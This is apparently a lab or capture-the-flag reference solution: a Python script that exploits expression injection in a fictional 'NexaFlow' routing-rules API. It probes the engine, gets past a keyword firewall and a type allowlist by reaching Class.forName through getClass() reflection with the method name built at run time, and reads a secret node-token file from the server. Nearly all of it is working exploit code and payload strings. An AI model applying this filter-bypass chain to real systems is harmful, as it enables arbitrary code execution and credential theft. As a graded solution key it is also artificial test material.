#!/usr/bin/env python3
"""REST-VH-03 Routing rules v3: a type allowlist that forgets getClass(). Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

A routing rule's conditions sit in a nested argument (when.all[].expr). The API firewall refuses T(, "new ",
forName, Runtime, ProcessBuilder and exec (case-insensitive, whitespace removed), and the rules service only lets
T(...) name java.lang.Math and java.time types. Methods on values are not restricted, so the script reaches
Class.forName through ''.getClass().getClass().getMethod(...) with the method name built at run time, then reads
the node token with Files.readString. Python 3 standard library only. Exit status 0: the node token was returned;
1: a step was blocked (the patched build stops at step 3).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

RULES = "/api/v3/routing/rules:test"
TOKEN_FILE = "/srv/worker/secrets/node-token"
# Class.forName, found on the Class object itself: no T(, no "forName" in the request.
FOR_NAME = "''.getClass().getClass().getMethod('for'.concat('Name'),''.getClass())"
READ_TOKEN = (f"{FOR_NAME}.invoke(null,'java.nio.file.Files')"
              f".readString({FOR_NAME}.invoke(null,'java.nio.file.Paths').get('{TOKEN_FILE}'))")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        return json.loads(self.text) if self.text else None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.app = app.rstrip("/")
        self.browser = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.browser.open(self.app + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.browser.open(self.app + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def api(self, method: str, path: str, body=None, headers: dict | None = None,
            content_type: str = "application/json") -> Response:
        hdrs = {"X-API-Key": self.key, **(headers or {})}
        data = None
        if body is not None:
            data = body.encode() if isinstance(body, str) else json.dumps(body).encode()
            hdrs["Content-Type"] = content_type
        req = urllib.request.Request(self.app + path, data=data, method=method, headers=hdrs)
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def test_rule(nf: NexaFlow, *exprs: str) -> Response:
    return nf.api("POST", RULES, {"when": {"all": [{"expr": e} for e in exprs]}})


def value_of(r: Response):
    return r.json()["conditions"][0]["value"]


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")

    # 1. The v3 document: a rule's conditions are in when.all[] / when.any[], each one an expr.
    doc = nf.api("GET", "/api/v3/openapi.json").json()
    print(f"[1] v3 OpenAPI: POST /api/v3{next(p for p in doc['paths'] if 'routing' in p)}")
    legit = nf.api("POST", RULES, {"request": "PR-2026-0042", "when": {"any": [
        {"expr": "amount > 25000"}, {"expr": "department == 'Finance'"}]}})
    print(f"    a rule: {legit.status} matched={legit.json().get('matched')}")

    # 2. What the engine and the firewall say.
    broken = test_rule(nf, "amount >")
    print(f"[2] amount > : {broken.status} {broken.json()['error']['message']}")
    for probe in ("T(java.lang.Math).max(1, 2)", "new java.io.File('/')"):
        r = test_rule(nf, probe)
        print(f"    {probe}: {r.status} {r.headers.get('X-Firewall-Rule')}")

    # 3. Methods on values: a Class object comes back, so the context is not a read-only data binding.
    r = test_rule(nf, "''.getClass().getName()")
    if r.status != 200 or value_of(r) != "java.lang.String":
        raise Blocked(f"step 3: methods on values are not evaluated ({r.status}: {r.text[:200]})")
    print("[3] ''.getClass().getName() = java.lang.String")
    r = test_rule(nf, FOR_NAME)
    print(f"    {FOR_NAME} = {value_of(r) if r.status == 200 else r.status}")

    # 4. Class.forName by reflection, then Files.readString(Paths.get(...)).
    r = test_rule(nf, READ_TOKEN)
    value = value_of(r) if r.status == 200 else None
    if not isinstance(value, str) or not re.fullmatch(r"[0-9a-f]{32}", value.strip()):
        raise Blocked(f"step 4: the file was not read ({r.status}: {r.text[:200]})")
    print(f"[4] condition value: {value.strip()}  ({len(READ_TOKEN)} characters, no firewall rule matched)")
    return value.strip()


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: node token of api-vh-routing: {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
